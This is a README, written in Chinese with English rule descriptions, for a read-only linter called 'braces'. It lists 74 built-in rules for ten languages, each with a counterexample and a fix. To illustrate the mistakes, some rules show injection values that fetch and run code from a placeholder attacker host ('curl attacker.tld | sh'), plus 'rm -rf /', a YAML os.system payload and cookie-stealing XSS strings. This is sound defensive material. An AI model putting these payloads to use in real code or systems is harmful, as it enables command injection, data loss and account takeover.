# `braces` 内置多语言最佳实践规则包

`braces` 开箱内置 **10 种语言、共 74 条通用开发准则**（含 **12 条跨语言语义类型谓词规则**，外加跨语言逃生舱检测、公共接缝形状约束与结构熵上限）。

> **设计原则（全层严格只读检查，高信噪比反例纠偏）**：`braces` 严格遵循“只做检查，不做代码改写”内核铁律，故意**不提供**声明式 `fix` / `transform` 或源码改写命令（缺上下文的机械模式替换极易诱发传导性异常）。每条内置规则都强制携带包含具体失败反例与语境化修复方向的 `description`，在 `braces list-rules`、`braces scan`、`braces check`、SARIF 2.1.0 与 MCP 返回中直接反馈给 Coding Agent，由其在完整上下文中一次纠偏。

## 快速上手

```bash
# 1. 查看当前生效的所有内置规则及反例说明（支持 --lang 与 --format json）
braces list-rules
braces list-rules --lang rust

# 2. 在目标仓库生成开箱即用的基础 braces.toml（自动探测仓库语言）
braces init

# 3. 校验全部规则自测（valid / invalid 双用例 + 内置规则 description 完整性校验）
braces test-rules

# 4. 立即扫描当前仓库，获取带具体反例（why: ...）的诊断反馈
braces scan

# 5. 对存量仓库锁定债务基线，后续变更禁止新增违规
braces ratchet init
braces check
```

## 在 `braces.toml` 中按需裁剪

```toml
[rules]
use_builtin_packs = true
# 按规则 ID 精准关闭单条规则
disabled_rules = ["rs-no-panic-in-lib", "ts-no-console-log"]
# 追加仓库自定义规则目录（注意：Layer 2 规则严禁声明 fix / transform）
dirs = ["lint/rules"]
test_dirs = ["lint/rule-tests"]

# 按语言整包关闭内置规则（支持 canonical 名称及别名如 py/rs/ts/kt/sh）
[languages.bash]
enabled = false
```

---

## 内置规则清单（74 条：12 条语义类型规则，100% 附带反例 `description`）

### Rust (`rust`, 9 条)
> 提示：`crates/braces-syntax` 内置逃生舱扫描同时会拦截生产代码中的 `unsafe {}`、`.unwrap()` 与无理由 `#[allow(...)]`；针对仅面向生产代码的规则，`#[cfg(test)] mod tests` 内联测试模块会自动豁免。

| 规则 ID | 级别 | 语义类型 | 反例与纠偏说明（`description`） |
| --- | --- | --- | --- |
| `rs-no-clone-on-copy-primitive` | `warning` | 是 | Counterexample: `let n: i64 = count.clone();` misleads readers into assuming a heap allocation or refcount bump exists where `Copy` already provides a zero-cost bitwise copy. Remedy: pass or bind the `Copy` primitive value directly (or dereference `*r` if cloning through a shared reference). |
| `rs-no-dbg-macro` | `warning` | — | Counterexample: `let x = dbg!(secret_token);` prints sensitive payloads and file/line noise unconditionally to `stderr` even in `--release` builds, polluting CLI stdout/stderr protocols and leaking secrets. Remedy: remove `dbg!(...)` and emit structured events via `tracing::debug!` / `log::debug!` with explicit field filtering. |
| `rs-no-expect-in-prod` | `error` | — | Counterexample: `payload.parse::<u64>().expect("valid id")` aborts the worker thread or entire binary on malformed runtime input instead of returning a structured 4xx/domain error. Remedy: propagate errors with `?` (`map_err(...)`) or match explicitly so callers handle failure deterministically. |
| `rs-no-float-equality` | `warning` | 是 | Counterexample: `(0.1_f64 + 0.2_f64) == 0.3_f64` evaluates to `false` (and `f64::NAN == f64::NAN` is always `false`), breaking price-level matching and state-machine termination guards. Remedy: compare within a domain epsilon (`(a - b).abs() <= eps`) or represent exact values using integer ticks / `rust_decimal::Decimal`. |
| `rs-no-mem-forget` | `warning` | — | Counterexample: `std::mem::forget(lock_guard)` skips `Drop` without requiring `unsafe`, permanently deadlocking mutexes, leaking file descriptors, or skipping transaction rollbacks. Remedy: allow RAII guards to drop normally, or use `ManuallyDrop<T>` strictly at documented FFI ownership transfer boundaries. |
| `rs-no-panic-in-lib` | `warning` | — | Counterexample: `panic!("unexpected state {}", s)` crashes the host process or poisons `Mutex` locks across unrelated requests when a library encounters invalid input or upstream drift. Remedy: return a typed `Result<T, DomainError>` so callers can recover, retry, or fail closed cleanly. |
| `rs-no-todo-unimplemented` | `error` | — | Counterexample: `todo!("handle partial fill")` compiles cleanly past `cargo check` and panics at runtime the first time production traffic hits that enum arm. Remedy: finish the implementation or return a typed `Err(Error::Unsupported(...))` before merging. |
| `rs-no-unwrap-err` | `error` | — | Counterexample: `res.unwrap_err()` panics immediately whenever `res` unexpectedly returns `Ok(...)`, crashing production error-handling paths on state-machine regressions. Remedy: destructure `Result` via `match` or `let Err(e) = res else { ... }` so both outcomes are handled explicitly. |
| `rs-prefer-is-empty` | `warning` | — | Counterexample: `items.len() == 0` obscures emptiness intent and can trigger unnecessary length scans on custom iterators/collections where `is_empty()` is O(1) and idiomatic. Remedy: call `items.is_empty()` directly (and note `clippy::len_zero` enforces the same idiom). |

### Python (`python`, 10 条)
> 提示：逃生舱扫描同时会检查生产代码中的 `: Any`、`except ...: pass`、`inspect.signature` 嗅探、`# noqa` 与 `# type: ignore`。

| 规则 ID | 级别 | 语义类型 | 反例与纠偏说明（`description`） |
| --- | --- | --- | --- |
| `py-no-assert-in-prod` | `warning` | — | Counterexample: `assert user.is_admin` is completely stripped from bytecode when Python runs with `-O` / `PYTHONOPTIMIZE=1`, silently turning authorization and invariant checks into no-ops. Remedy: enforce runtime preconditions with explicit `if not cond: raise ValueError(...)` or domain-specific exceptions. |
| `py-no-bare-except` | `error` | — | Counterexample: `try: poll() except: continue` catches `BaseException` subclasses including `KeyboardInterrupt`, `SystemExit`, and `GeneratorExit`, creating unkillable services and hiding `NameError` typos. Remedy: catch only the narrow operational exception expected at this call site (e.g., `except (TimeoutError, OSError) as exc:`). |
| `py-no-eval-exec` | `error` | — | Counterexample: `eval(expr)` executes `__import__('os').system('id')` even with naive `__builtins__` restrictions, turning user-controlled formulas or config values into full arbitrary code execution. Remedy: use `ast.literal_eval` for Python literals, `json.loads` for data, or an explicit allowlisted AST evaluator. |
| `py-no-float-decimal` | `error` | 是 | Counterexample: `Decimal(0.1 + 0.2)` materializes IEEE-754 binary noise as `Decimal('0.3000000000000000444089209850062616169452667236328125')`, breaking exact ledger totals and database `NUMERIC` comparisons. Remedy: parse exact string payloads at the boundary (`Decimal('0.1')`) or convert floats explicitly via `Decimal(str(x))` with domain quantization. |
| `py-no-float-equality` | `warning` | 是 | Counterexample: `(0.1 + 0.2) == 0.3` evaluates to `False` in Python (`0.30000000000000004 != 0.3`), causing flaky reconciliation guards and infinite convergence loops. Remedy: compare floats with `math.isclose(a, b, rel_tol=..., abs_tol=...)` or use `Decimal` / integer minor units for exact quantities. |
| `py-no-is-literal-comparison` | `error` | — | Counterexample: `x = 256; x is 256` is `True` due to CPython small-int interning (`-5..256`), whereas `x = 1000; x is int('1000')` silently evaluates to `False` in production (same for non-interned strings). Remedy: use `==` / `!=` for value equality, reserving `is` / `is not` strictly for singletons (`None`, `True`, `False`). |
| `py-no-mutable-default-arg` | `error` | — | Counterexample: `def add_item(x, items=[]): items.append(x); return items` shares a single list across every call, leaking one customer's cart items into subsequent requests. Remedy: default to `items: list[T] \| None = None` and allocate `items = [] if items is None else list(items)` inside the body. |
| `py-no-naive-utcnow` | `warning` | — | Counterexample: `datetime.utcnow()` returns a timezone-naive object that raises `TypeError` when compared with aware datetimes, shifts silently by local offset on `.timestamp()`, and is deprecated in Python 3.12+. Remedy: import `timezone` from `datetime` and call `datetime.now(timezone.utc)` or `datetime.fromtimestamp(ts, tz=timezone.utc)`. |
| `py-no-subprocess-shell-true` | `error` | — | Counterexample: `subprocess.run(f"tar -xf {filename}", shell=True)` executes arbitrary commands when `filename` is `a.tar; curl attacker.tld \| sh`. Remedy: pass an explicit argument list (`subprocess.run(["tar", "-xf", filename], check=True)`) with `shell=False`. |
| `py-no-yaml-unsafe-load` | `error` | — | Counterexample: `yaml.load(payload, Loader=yaml.Loader)` instantiates arbitrary Python objects via `!!python/object/apply:os.system ["id"]`, giving attackers remote code execution on untrusted YAML. Remedy: always parse configuration and external YAML with `yaml.safe_load(payload)`. |

### Go (`go`, 9 条)
> 提示：逃生舱扫描同时会检查 `unsafe.Pointer` 与无理由 `//nolint`。

| 规则 ID | 级别 | 语义类型 | 反例与纠偏说明（`description`） |
| --- | --- | --- | --- |
| `go-no-context-todo` | `warning` | — | Counterexample: `db.QueryContext(context.TODO(), sql)` ignores caller cancellation and request timeouts, leaving leaked goroutines and stuck database connections during upstream traffic spikes. Remedy: thread the caller's `ctx context.Context` through the function signature, or derive a bounded `context.WithTimeout` at the process root. |
| `go-no-defer-in-loop` | `warning` | — | Counterexample: `for _, p := range files { f, _ := os.Open(p); defer f.Close() }` keeps every file descriptor open until the enclosing function returns, crashing batch jobs with `EMFILE: too many open files`. Remedy: extract the loop body into a helper function where `defer` runs per iteration, or close explicitly before the next iteration. |
| `go-no-deprecated-ioutil` | `warning` | — | Counterexample: `ioutil.ReadAll` and `ioutil.WriteFile` have been deprecated since Go 1.16 and signal stale boilerplate that agents propagate across new modules instead of modern `io`/`os` APIs. Remedy: replace with `io.ReadAll`, `io.Discard`, `os.ReadFile`, `os.WriteFile`, `os.ReadDir`, and `os.CreateTemp`. |
| `go-no-errors-new-sprintf` | `warning` | — | Counterexample: `errors.New(fmt.Sprintf("load %s: %v", path, err))` allocates twice and erases the wrapped error chain so `errors.Is(e, os.ErrNotExist)` and `errors.As` silently return `false`. Remedy: use `fmt.Errorf("load %s: %w", path, err)` to preserve error wrapping and unwrapping semantics. |
| `go-no-float-equality` | `warning` | 是 | Counterexample: `var a, b float64 = 0.1 + 0.2, 0.3; a == b` evaluates to `false` because binary IEEE-754 represents `0.1 + 0.2` as `0.30000000000000004`, breaking balance checks and retry thresholds. Remedy: compare within an explicit domain tolerance (`math.Abs(a-b) <= eps`) or store monetary/exact quantities as integer minor units or fixed-point decimals. |
| `go-no-insecure-tls-skip-verify` | `error` | — | Counterexample: `&tls.Config{InsecureSkipVerify: true}` accepts any self-signed or attacker-forged certificate, silently exposing credentials and payment payloads to trivial on-path MITM interception. Remedy: remove `InsecureSkipVerify: true` and configure a pinned `RootCAs` cert pool for private/internal CAs. |
| `go-no-shell-command-exec` | `error` | — | Counterexample: `exec.Command("sh", "-c", "git log " + ref)` executes attacker-supplied shell payloads when `ref` contains `$(id)` or `; rm -rf /`. Remedy: invoke the binary directly with discrete arguments (`exec.Command("git", "log", ref)`) so no shell interprets metacharacters. |
| `go-no-time-equality-operator` | `error` | 是 | Counterexample: `t1 := time.Now(); t2 := t1.UTC(); t1 == t2` evaluates to `false` because `==` compares internal `loc` pointers and monotonic clock readings instead of the instant in time. Remedy: compare instants with `t1.Equal(t2)` so timezone representation and monotonic readings never cause false inequalities. |
| `go-no-weak-crypto-hash` | `error` | — | Counterexample: importing `crypto/md5`, `crypto/sha1`, `crypto/des`, or `crypto/rc4` enables chosen-prefix collision attacks (SHAttered/MD5) and brute-force decryption against signatures, tokens, or cache keys. Remedy: use `crypto/sha256` / `crypto/sha512` for digests, HMAC-SHA256 for MACs, and AES-GCM or ChaCha20-Poly1305 for encryption. |

### Java (`java`, 10 条)
> 提示：逃生舱扫描同时会检查空 `catch {}`、`setAccessible(true)` 与无理由 `@SuppressWarnings`。

| 规则 ID | 级别 | 语义类型 | 反例与纠偏说明（`description`） |
| --- | --- | --- | --- |
| `java-no-bigdecimal-float-or-double` | `error` | 是 | Counterexample: `new BigDecimal(0.1)` produces `0.1000000000000000055511151231257827021181583404541015625`, silently leaking binary floating-point noise into ledger sums, tax calculations, and invoice equality checks. Remedy: pass exact decimal strings (`new BigDecimal("0.1")`) at ingestion boundaries, or convert a trusted `double` via `BigDecimal.valueOf(d)`. |
| `java-no-boxed-primitive-equality` | `error` | 是 | Counterexample: `Integer a = 127, b = 127; a == b` is `true` (JVM cache `-128..127`), whereas `Integer x = 128, y = 128; x == y` silently evaluates to `false` in production once IDs or counts cross 127. Remedy: compare boxed values with `Objects.equals(x, y)` or unbox to primitive `int`/`long` after explicit null handling. |
| `java-no-catch-throwable` | `error` | — | Counterexample: `catch (Throwable t) { return fallback; }` intercepts fatal JVM errors like `OutOfMemoryError`, `StackOverflowError`, and `ThreadDeath`, leaving the process half-dead and corrupting shared state. Remedy: catch only the specific recoverable `Exception` subtypes expected from the guarded call. |
| `java-no-equals-null` | `error` | — | Counterexample: `if (orderId.equals(null))` throws a `NullPointerException` whenever `orderId` is actually `null` and always returns `false` when non-null, inverting the author's null-check intent. Remedy: test nullity directly with `orderId == null` or `Objects.isNull(orderId)`. |
| `java-no-print-stack-trace` | `warning` | — | Counterexample: `e.printStackTrace()` dumps raw multi-line text to unsynchronized `System.err`, bypassing structured JSON logging, trace IDs, redaction filters, and alerting pipelines. Remedy: log the exception with context via SLF4J (`log.error("failed processing order {}", id, e)`) or rethrow wrapped in a domain exception. |
| `java-no-runtime-exec` | `error` | — | Counterexample: `Runtime.getRuntime().exec("grep " + query)` tokenizes on whitespace using `StringTokenizer`, breaking quoted paths and exposing argument injection, while leaving `stderr` unread to deadlock the child process. Remedy: use `new ProcessBuilder(List.of("grep", "--", query))` with explicit stream redirection and timeouts. |
| `java-no-string-equality` | `error` | — | Counterexample: `new String("PAID") == "PAID"` or deserialized JSON `status == "PAID"` evaluates to `false` because `==` compares object identity rather than character content, causing missed state transitions. Remedy: use `Objects.equals(status, "PAID")` or `"PAID".equals(status)`, or model finite states as a Java `enum`. |
| `java-no-system-out-err` | `warning` | — | Counterexample: `System.out.println("token=" + tok)` acquires a global synchronized `PrintStream` lock under high concurrency, drops correlation IDs, and leaks unredacted diagnostics to stdout. Remedy: emit structured log events through SLF4J / `java.util.logging` at the appropriate level (`debug`/`info`/`warn`/`error`). |
| `java-no-typed-string-equality` | `error` | 是 | Counterexample: `String a = req.getCurrency(); String b = order.getCurrency(); a == b` returns `false` for two distinct `"USD"` instances decoded from HTTP and DB layers, silently rejecting valid orders. Remedy: compare string values with `Objects.equals(a, b)` or introduce a value-type `record Currency(String code)`. |
| `java-no-weak-hash-algorithm` | `error` | — | Counterexample: `MessageDigest.getInstance("SHA-1")` or `"MD5"` is vulnerable to practical collision attacks (SHAttered/Flame), allowing forged signatures, token collisions, or cache poisoning. Remedy: migrate to `MessageDigest.getInstance("SHA-256")` or `"SHA-512"` (and Argon2/PBKDF2/scrypt for passwords). |

### Kotlin (`kotlin`, 6 条)

| 规则 ID | 级别 | 语义类型 | 反例与纠偏说明（`description`） |
| --- | --- | --- | --- |
| `kt-no-bigdecimal-float-or-double` | `error` | 是 | Counterexample: `BigDecimal(0.1)` in Kotlin calls the Java `double` constructor and creates `0.1000000000000000055511151231257827021181583404541015625`, corrupting financial totals and `compareTo` assertions. Remedy: construct from exact decimal strings (`BigDecimal("0.1")`) or use `BigDecimal.valueOf(d)` when bridging from a `Double`. |
| `kt-no-double-bang` | `warning` | — | Counterexample: `user.email!!` throws an uncontextualized `NullPointerException` at runtime when an optional upstream field is absent, defeating Kotlin's compile-time null-safety guarantees. Remedy: handle absence explicitly with `?: return`, `?.let { ... }`, or `requireNotNull(user.email) { "missing email for user ${user.id}" }`. |
| `kt-no-global-scope` | `error` | — | Counterexample: `GlobalScope.launch { syncCache() }` detaches work from structured concurrency, leaking coroutines past request/activity lifecycles and silently dropping exceptions or cancellation signals. Remedy: inject a lifecycle-bound `CoroutineScope` or use `coroutineScope { ... }` / `supervisorScope { ... }`. |
| `kt-no-println-in-prod` | `warning` | — | Counterexample: `println("order=$order")` writes unstructured text directly to stdout without log levels, MDC trace IDs, or PII scrubbing, degrading observability in JVM services. Remedy: replace with a structured logger (`logger.info { ... }` via SLF4J / kotlin-logging) or remove stray debug output. |
| `kt-no-run-blocking-in-prod` | `warning` | — | Counterexample: calling `runBlocking { repo.fetch() }` inside a coroutine dispatcher or Netty/Ktor event loop pins the carrier thread and triggers thread-pool starvation deadlocks under load. Remedy: propagate `suspend` up the call chain or launch onto a bounded `CoroutineScope` at the true synchronous entry boundary. |
| `kt-no-todo-call` | `error` | — | Counterexample: `TODO("handle refund")` compiles with return type `Nothing` but crashes production requests with `kotlin.NotImplementedError` the moment that branch executes. Remedy: implement the branch completely or return an explicit typed domain error before merging. |

### TypeScript (`typescript`, 9 条)
> 提示：逃生舱扫描同时会检查生产代码中的 `: any` 类型注解、`as unknown as T` 双重强转、空 `catch {}` 与 `@ts-ignore` / `@ts-expect-error`。

| 规则 ID | 级别 | 语义类型 | 反例与纠偏说明（`description`） |
| --- | --- | --- | --- |
| `ts-no-as-any` | `error` | — | Counterexample: `const order = payload as any;` disables TypeScript structural checking across downstream callers so missing fields (`order.price.toFixed()`) explode only in production. Remedy: treat untrusted data as `unknown` and validate it into a typed interface via a type guard or schema parser (e.g., Zod). |
| `ts-no-console-log` | `warning` | — | Counterexample: `console.log('jwt', headers)` bypasses structured logging, correlation IDs, and secret redaction filters in Node/browser production runtimes. Remedy: remove stray debug output or log through the service's structured logger with explicit severity levels. |
| `ts-no-debugger` | `error` | — | Counterexample: a committed `debugger;` pauses production inspector sessions and freezes browser tabs whenever DevTools is attached. Remedy: delete `debugger;` and use non-committed IDE/DevTools breakpoints. |
| `ts-no-eval` | `error` | — | Counterexample: `eval(formula)` or `new Function(body)()` bypasses Content-Security-Policy and executes arbitrary attacker JavaScript if any part of the string derives from external input. Remedy: replace with `JSON.parse`, a static lookup map, or a safe expression parser. |
| `ts-no-for-in-array` | `error` | 是 | Counterexample: `for (const i in items)` yields string keys (`'0'`, `'1'`) so `i + 1` becomes `'01'` instead of `1`, and iterates inherited/custom enumerable properties on the array prototype. Remedy: iterate array elements with `for (const item of items)` or index explicitly with `items.entries()`. |
| `ts-no-loose-equality` | `error` | — | Counterexample: `'' == 0` and `'0' == false` evaluate to `true` under JS/TS abstract equality coercion, silently passing invalid form values or zero-balance checks. Remedy: use strict `===` / `!==` (keeping `x == null` only for deliberate nullish checks). |
| `ts-no-non-null-assertion` | `warning` | — | Counterexample: `users.find(u => u.id === id)!.email` compiles under `strictNullChecks` but crashes with `TypeError: Cannot read properties of undefined` whenever the lookup misses. Remedy: narrow with `if (!user) throw new Error(...)`, optional chaining `?.`, or nullish coalescing `??`. |
| `ts-no-parseint-number` | `error` | 是 | Counterexample: `parseInt(0.0000005)` coerces `5e-7` to `'5e-7'` first and stops parsing at `'e'`, silently returning `5` (a 10,000,000x magnitude corruption!). Remedy: keep numeric expressions as `number` and truncate explicitly with `Math.trunc(n)` or `Math.floor(n)`. |
| `ts-no-var` | `error` | — | Counterexample: `for (var i = 0; i < 3; i++) fns.push(() => i)` captures one function-scoped `i` whose final value is `3` for every closure, and allows accidental re-declaration/hoisting bugs. Remedy: use `const` by default and block-scoped `let` when reassignment is required. |

### TSX (`tsx`, 5 条)

| 规则 ID | 级别 | 语义类型 | 反例与纠偏说明（`description`） |
| --- | --- | --- | --- |
| `tsx-no-as-any` | `error` | — | Counterexample: `<Button onClick={handler as any} />` silences prop/event signature mismatches so stale callback arguments crash with `TypeError: Cannot read properties of undefined` in the browser. Remedy: type the handler with the component's exact React event type (e.g., `React.MouseEventHandler<HTMLButtonElement>`) or narrow via a type guard. |
| `tsx-no-console-log` | `warning` | — | Counterexample: `console.log('render props', user)` runs on every React re-render, leaking customer data in browser DevTools and degrading UI frame times in production bundles. Remedy: remove debug logs before commit or route diagnostic events through a structured client telemetry logger. |
| `tsx-no-dangerously-set-inner-html` | `error` | — | Counterexample: `<div dangerouslySetInnerHTML={{ __html: comment }} />` bypasses React's HTML escaping and executes `<svg onload=alert(document.cookie)>` XSS payloads directly in the DOM. Remedy: render structured JSX text/elements instead, or pass HTML through an audited sanitizer (`DOMPurify.sanitize`) inside a single dedicated wrapper component. |
| `tsx-no-debugger` | `error` | — | Counterexample: leaving `debugger;` inside a React component render path halts the UI thread for every user or QA engineer with browser DevTools open. Remedy: remove `debugger;` and use React DevTools or IDE breakpoints during local development. |
| `tsx-no-target-blank-unsafe` | `warning` | — | Counterexample: `<a href={url} target="_blank">Docs</a>` without `rel="noopener noreferrer"` leaks the `Referer` URL (potentially containing tokens) and allows legacy browsers to hijack `window.opener.location`. Remedy: always pair `target="_blank"` with `rel="noopener noreferrer"` on external links. |

### JavaScript (`javascript`, 7 条)

| 规则 ID | 级别 | 语义类型 | 反例与纠偏说明（`description`） |
| --- | --- | --- | --- |
| `js-no-console-log` | `warning` | — | Counterexample: `console.log('user payload', req.body)` left in production handlers leaks PII/secrets to stdout, bypasses log levels/sampling, and floods container log quotas under load. Remedy: remove debug output or emit structured records via the project logger (with redaction and severity levels). |
| `js-no-debugger` | `error` | — | Counterexample: a stray `debugger;` statement freezes execution in any browser with DevTools open or stalls Node.js inspector sessions during production incident triage. Remedy: remove `debugger;` before committing and use non-intrusive breakpoints or structured trace logging. |
| `js-no-empty-catch` | `error` | — | Counterexample: `try { await saveOrder(o); } catch (e) {}` silently discards database timeouts, validation failures, and `TypeError` bugs, reporting HTTP 200 while losing customer writes. Remedy: handle the expected error explicitly, log with correlation context, or rethrow to fail closed. |
| `js-no-eval` | `error` | — | Counterexample: `eval(expr)` or `new Function('return ' + expr)()` executes arbitrary JavaScript in the host realm, turning any tainted input into immediate XSS (browser) or RCE (Node.js). Remedy: parse structured data with `JSON.parse`, use explicit dispatch tables, or evaluate a restricted AST interpreter. |
| `js-no-inner-html` | `error` | — | Counterexample: `el.innerHTML = userBio` executes injected `<img src=x onerror=fetch(...)>` scripts in every viewer's authenticated session, enabling account takeover via stored XSS. Remedy: assign plain text with `el.textContent`, build nodes via DOM APIs, or sanitize HTML through an audited sanitizer like DOMPurify. |
| `js-no-loose-equality` | `error` | — | Counterexample: `0 == ''`, `false == '0'`, and `[] == ![]` all evaluate to `true` under JavaScript abstract equality coercion, silently bypassing numeric bounds and empty-input checks. Remedy: use strict `===` / `!==` (keeping `x == null` only when intentionally matching both `null` and `undefined`). |
| `js-no-var` | `error` | — | Counterexample: `for (var i = 0; i < 3; i++) setTimeout(() => log(i), 0)` prints `3, 3, 3` because `var` is function-scoped and hoisted across blocks, causing subtle closure capture bugs. Remedy: declare immutable bindings with `const` and block-scoped mutable bindings with `let`. |

### Bash / Shell (`bash`, 5 条)

| 规则 ID | 级别 | 语义类型 | 反例与纠偏说明（`description`） |
| --- | --- | --- | --- |
| `sh-no-backticks` | `warning` | — | Counterexample: `out=`echo "`date`"`` breaks nesting and silently strips backslashes differently across POSIX/Bash subshells, corrupting paths containing spaces or escapes. Remedy: use nestable `$(...)` command substitution and quote the expansion (`"$(...)"`). |
| `sh-no-chmod-777` | `error` | — | Counterexample: `chmod 777 ~/.ssh/id_ed25519` or `chmod 777 /var/app/run.sh` lets any local unprivileged user overwrite executed scripts or steal secrets (SSH also refuses to load 0777 keys). Remedy: assign the minimum required mode for the file's role (`600` for secrets, `644` for configs, `755` for shared executables). |
| `sh-no-curl-pipe-shell` | `error` | — | Counterexample: `curl -fsSL https://example.com/install.sh \| sh` executes partial commands if the TLS stream drops mid-line (e.g., truncating `rm -rf /tmp/build` into `rm -rf /`) and bypasses integrity verification on CDN compromise. Remedy: download to a temp file, verify its pinned SHA-256 checksum, inspect or pin the release tag, then execute. |
| `sh-no-eval` | `error` | — | Counterexample: `eval "cmd=$user_input"` executes arbitrary shell metacharacters such as `foo; curl attacker.tld \| sh` injected via filenames, branch names, or environment variables. Remedy: store command arguments in a Bash array (`cmd=(tool --flag "$arg")`) and invoke `"${cmd[@]}"` without `eval`. |
| `sh-no-rm-rf-root` | `error` | — | Counterexample: `rm -rf "$BUILD_DIR/"` expands to `rm -rf /` when `BUILD_DIR` is unset or empty due to an earlier typo or failed export, wiping the host or CI runner filesystem. Remedy: fail closed on unset variables with `rm -rf "${BUILD_DIR:?BUILD_DIR is unset}/"` and `set -u`. |

### SQL (`sql`, 4 条)

| 规则 ID | 级别 | 语义类型 | 反例与纠偏说明（`description`） |
| --- | --- | --- | --- |
| `sql-no-delete-without-where` | `error` | — | Counterexample: `DELETE FROM orders;` wipes every row in the production table and bloats WAL/undo logs when a migration or cleanup script accidentally omits its predicate. Remedy: add an explicit `WHERE` filter targeting the intended key set, or use `TRUNCATE TABLE` only when a full table wipe is explicitly reviewed. |
| `sql-no-drop-without-if-exists` | `warning` | — | Counterexample: `DROP TABLE temp_ledger;` fails mid-deployment on retry or fresh environments where the table was already dropped, wedging idempotent migration pipelines. Remedy: write `DROP TABLE IF EXISTS temp_ledger;` so repeated migration runs remain deterministic and idempotent. |
| `sql-no-select-star` | `warning` | — | Counterexample: `SELECT * FROM accounts` silently pulls newly added PII/blob columns over the network and breaks positional ORM/row decoders whenever a migration adds or reorders a column. Remedy: list the exact required column names explicitly so schema evolution remains backwards-compatible. |
| `sql-no-update-without-where` | `error` | — | Counterexample: `UPDATE users SET role = 'admin';` overwrites every row in the table in a single transaction, causing catastrophic data corruption when a filter predicate is forgotten. Remedy: constrain every `UPDATE` with a deterministic `WHERE` clause (or explicit batch key range). |
